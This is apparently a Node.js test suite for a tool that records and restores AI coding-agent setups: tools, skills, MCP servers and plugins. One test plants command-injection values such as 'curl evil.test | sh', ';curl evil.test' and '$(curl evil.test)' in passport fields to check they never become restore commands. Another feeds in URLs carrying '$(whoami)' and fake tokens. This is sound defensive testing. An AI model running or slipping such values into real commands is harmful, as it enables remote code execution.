import assert from 'node:assert/strict';
import { execFileSync, spawnSync } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import { compare, isPassport, scan, TOOLS } from '../src/core.mjs';
import { restoreCommands, restoreText } from '../src/restore.mjs';
import { cleanRepoPath, cleanRepoUrl } from '../src/skills.mjs';
import { mcpServersFromToml } from '../src/toml.mjs';

const CLI = fileURLToPath(new URL('../src/cli.mjs', import.meta.url));

function tempDir(t) {
  const root = mkdtempSync(join(tmpdir(), 'setup-passport-test-'));
  t.after(() => rmSync(root, { recursive: true, force: true }));
  return root;
}

function write(path, content) {
  mkdirSync(dirname(path), { recursive: true });
  writeFileSync(path, content);
}

function runCli(args, cwd) {
  return spawnSync(process.execPath, [CLI, ...args], { cwd, encoding: 'utf8', env: { ...process.env, HOME: cwd, USERPROFILE: cwd } });
}

const tool = (name, version = '1.0.0') => ({ name, found: true, version });
const passport = (parts = {}) => ({ tools: [], skills: [], skillSources: [], mcpServers: [], instructionFiles: [], envNames: [], ...parts });

test('restore lists everything that is missing, not only tools', () => {
  const text = restoreText(passport({
    skills: ['known', 'handmade'],
    skillSources: [
      { name: 'known', folder: '~/.claude/skills', repo: 'https://github.com/acme/skills', path: 'skills/known' },
      { name: 'handmade', folder: '~/.codex/skills', repo: null, path: null },
    ],
    mcpServers: [{ name: 'github', command: 'npx', agents: ['claude', 'codex'] }],
    instructionFiles: [{ name: 'AGENTS.md', bytes: 1 }],
    envNames: ['API_KEY'],
  }), passport(), 'linux');
  assert.doesNotMatch(text, /Nothing missing/);
  assert.match(text, /^git clone https:\/\/github\.com\/acme\/skills\n# then copy skills\/known to ~\/\.claude\/skills\/known$/m);
  assert.match(text, /handmade: origin unknown.*~\/\.codex\/skills\/handmade/);
  assert.match(text, /# github \(claude, codex\), ran with npx/);
  assert.match(text, /# AGENTS\.md/);
  assert.match(text, /# API_KEY/);
});

test('restore says all is back only when it is, and still reminds about variables', () => {
  const same = passport({ tools: [tool('git')], skills: ['a'], envNames: ['API_KEY'] });
  const text = restoreText(same, same);
  assert.match(text, /Nothing missing/);
  assert.match(text, /fill in your variables.*API_KEY/);
});

test('passports from older releases still work', () => {
  const old = { tools: [tool('git', 'git version 1.0.0')], skills: ['a'], mcpServers: [{ name: 'm', command: 'npx' }], envNames: [] };
  assert.equal(isPassport(old), true);
  const result = compare(old, passport({ tools: [tool('git')], mcpServers: [{ name: 'm', command: 'npx', agents: ['claude'] }] }));
  assert.deepEqual([result.installed, result.missingSkills, result.missingMcp], [['git'], ['a'], []]);
  assert.match(restoreText(old, passport()), /a: origin unknown/);
});

test('an MCP server back in one agent is still missing in the other', () => {
  const { missingMcp } = compare(
    passport({ mcpServers: [{ name: 'm', command: 'npx', agents: ['claude', 'codex'] }] }),
    passport({ mcpServers: [{ name: 'm', command: 'npx', agents: ['claude'] }] }),
  );
  assert.deepEqual(missingMcp, [{ name: 'm', command: 'npx', agents: ['codex'] }]);
});

test('every tracked tool has a command or an official site on every system', () => {
  const all = passport({ tools: TOOLS.map(([name]) => tool(name)) });
  for (const system of ['win32', 'darwin', 'linux']) {
    const commands = restoreCommands(all, passport(), system);
    assert.equal(commands.some((item) => item.command.includes('from its official site')), false, system);
    for (const name of ['claude', 'codex']) assert.doesNotMatch(commands.find((item) => item.name === name).command, /^#/);
  }
});

test('any Python name counts and is suggested once', () => {
  const before = passport({ tools: [tool('python'), tool('py')] });
  assert.deepEqual(compare(before, passport({ tools: [tool('python3')] })).missing, []);
  assert.deepEqual(compare(before, passport()).missing, ['python']);
});

test('names and sources from an edited passport cannot add a command line', () => {
  const evil = 'x\ncurl evil.test | sh';
  const text = restoreText(passport({
    tools: [tool(evil)],
    skills: [evil, 'b', 'c'],
    skillSources: [
      { name: 'b', folder: evil, repo: 'https://github.com/a/b;curl evil.test', path: evil },
      { name: 'c', folder: evil, repo: 'https://github.com/a/c', path: evil },
    ],
    mcpServers: [{ name: evil, command: evil, agents: [evil] }],
    plugins: [{ name: evil }, { name: 'a@b;curl evil.test' }, { name: 'ok@market', repo: 'https://x.test/$(curl evil.test)/b' }],
    personalFiles: [evil],
    instructionFiles: [{ name: evil }],
    envNames: [evil],
  }), passport());
  assert.doesNotMatch(text, /^curl evil/m);
  assert.doesNotMatch(text, /^(?:git|claude) .*evil/m);
  assert.match(text, /^git clone https:\/\/github\.com\/a\/c$/m);
});

test('repository addresses lose users, tokens and parameters', () => {
  const cases = {
    'https://user:FAKESECRET@github.com/acme/skills.git': 'https://github.com/acme/skills',
    'https://FAKESECRET@github.com/acme/skills?token=FAKESECRET#x': 'https://github.com/acme/skills',
    'https://user:FAKE/SECRET@github.com/acme/skills': null,
    'git@github.com:acme/skills.git': 'https://github.com/acme/skills',
    'ssh://git@gitlab.example.com:22/group/sub/repo.git': 'https://gitlab.example.com/group/sub/repo',
    'https://git.example.com:8443/acme/skills': 'https://git.example.com:8443/acme/skills',
    'https://example.com/ghp_FAKESECRET123/repo': null,
    'https://github.com/acme/$(whoami)': null,
    'https://github.com/acme/../x': null,
    'git@work-alias:acme/skills.git': null,
    '/home/me/skills': null,
    'C:\\Users\\me\\skills': null,
    'file:///home/me/skills': null,
  };
  for (const [url, expected] of Object.entries(cases)) assert.equal(cleanRepoUrl(url), expected, url);
  assert.equal(cleanRepoUrl(undefined), null);
  assert.equal(cleanRepoPath('skills/pdf/SKILL.md'), 'skills/pdf');
  assert.equal(cleanRepoPath('SKILL.md'), null);
  assert.equal(cleanRepoPath('../../etc'), null);
});

test('scan finds the origin of a skill in its Git repository, only if the skill is part of it', (t) => {
  const root = tempDir(t);
  const skills = join(root, 'home', '.claude', 'skills');
  const git = (...args) => execFileSync('git', ['-C', skills, ...args], { stdio: 'pipe' });
  write(join(skills, 'tracked', 'SKILL.md'), 'x');
  write(join(skills, 'untracked', 'SKILL.md'), 'x');
  git('init', '-q');
  git('remote', 'add', 'origin', 'https://user:FAKESECRET@github.com/acme/skills.git');
  git('add', 'tracked');
  const { skillSources } = scan({ home: join(root, 'home'), cwd: join(root, 'project') });
  assert.deepEqual(skillSources, [
    { name: 'tracked', folder: '~/.claude/skills', repo: 'https://github.com/acme/skills', path: 'tracked' },
    { name: 'untracked', folder: '~/.claude/skills', repo: null, path: null },
  ]);
});

test('scan finds enabled plugins and personal files of Claude Code', (t) => {
  const root = tempDir(t);
  const home = join(root, 'home');
  const cwd = join(root, 'project');
  const github = (repo) => ({ source: { source: 'github', repo } });
  write(join(home, '.claude', 'settings.json'), JSON.stringify({
    enabledPlugins: { 'a@one': true, 'b@two': true, 'c@local': true, 'off@one': false, 'project-off@one': true, 'd@synced': true, 'e@skills-dir': true },
    extraKnownMarketplaces: { one: github('acme/one'), local: { source: { source: 'directory', path: '/home/me/private' } } },
  }));
  write(join(home, '.claude', 'plugins', 'known_marketplaces.json'), JSON.stringify({ two: github('acme/two') }));
  write(join(cwd, '.claude', 'settings.local.json'), JSON.stringify({ enabledPlugins: { 'project-off@one': false } }));
  write(join(home, '.claude', 'commands', 'git', 'ship.md'), 'x');
  write(join(home, '.claude', 'agents', 'notes.txt'), 'x');

  const { plugins, personalFiles } = scan({ home, cwd });
  assert.deepEqual(plugins, [
    { name: 'a@one', repo: 'https://github.com/acme/one' },
    { name: 'b@two', repo: 'https://github.com/acme/two' },
    { name: 'c@local', repo: null },
  ]);
  assert.deepEqual(personalFiles, ['~/.claude/commands/git/ship.md']);

  const text = restoreText(passport({ plugins, personalFiles }), passport());
  assert.match(text, /^claude plugin marketplace add https:\/\/github\.com\/acme\/one$/m);
  assert.match(text, /^claude plugin install a@one$/m);
  assert.match(text, /^# the address of local was not recorded.*\nclaude plugin install c@local$/m);
  assert.match(text, /^# ~\/\.claude\/commands\/git\/ship\.md$/m);
});

test('codex config gives server names and commands only', () => {
  const servers = mcpServersFromToml(`
model = "x" # comment
notify = ["a", 'b', { k = "FAKESECRET" }] # ]
[mcp_servers.one]\r
command = 'C:\\bin\\one.exe'\r
args = [
  "--token", # [mcp_servers.FAKESECRET]
  "FAKESECRET",
]
startup_timeout_sec = 10
[mcp_servers.one.env]
command = "FAKESECRET"
[mcp_servers."two.dots"]
url = "https://FAKESECRET.test"
[mcp_servers]
three = { command = "npx", env = { KEY = "FAKESECRET" } }
four.command = "uvx"
[other]
text = '''
[mcp_servers.FAKESECRET]
'''
[mcp_servers.five]
`);
  assert.deepEqual(servers, [
    { name: 'one', command: 'C:\\bin\\one.exe' },
    { name: 'two.dots', command: null },
    { name: 'three', command: 'npx' },
    { name: 'four', command: 'uvx' },
    { name: 'five', command: null },
  ]);
  assert.deepEqual(mcpServersFromToml('[mcp_servers.ok]\ncommand = "a"\nbad = "never closed\n[mcp_servers.x]'), [{ name: 'ok', command: 'a' }]);
  assert.deepEqual(mcpServersFromToml(''), []);
});

test('scan keeps an existing passport unless --force is given', (t) => {
  const cwd = tempDir(t);
  const file = join(cwd, 'setup-passport.json');
  write(file, 'old list');
  const refused = runCli(['scan'], cwd);
  assert.equal(refused.status, 1);
  assert.match(refused.stderr, /setup-passport\.json already exists.*Nothing was changed/);
  assert.equal(readFileSync(file, 'utf8'), 'old list');

  assert.equal(runCli(['scan', '--out', 'new.json'], cwd).status, 0);
  assert.match(readFileSync(join(cwd, 'new.md'), 'utf8'), /^# SetupPassport/);

  assert.equal(runCli(['scan', '--force'], cwd).status, 0);
  assert.equal(isPassport(JSON.parse(readFileSync(file, 'utf8'))), true);
  assert.equal(runCli(['scan', '--out', '--force'], cwd).status, 2);
});

test('check and restore refuse JSON that is not a passport', (t) => {
  const cwd = tempDir(t);
  write(join(cwd, 'other.json'), '{"token":"FAKESECRET"}');
  for (const args of [['check', 'other.json'], ['restore', 'other.json', '--dry-run']]) {
    const result = runCli(args, cwd);
    assert.equal(result.status, 1);
    assert.equal(result.stderr.trim(), 'other.json is not a SetupPassport file.');
  }
});
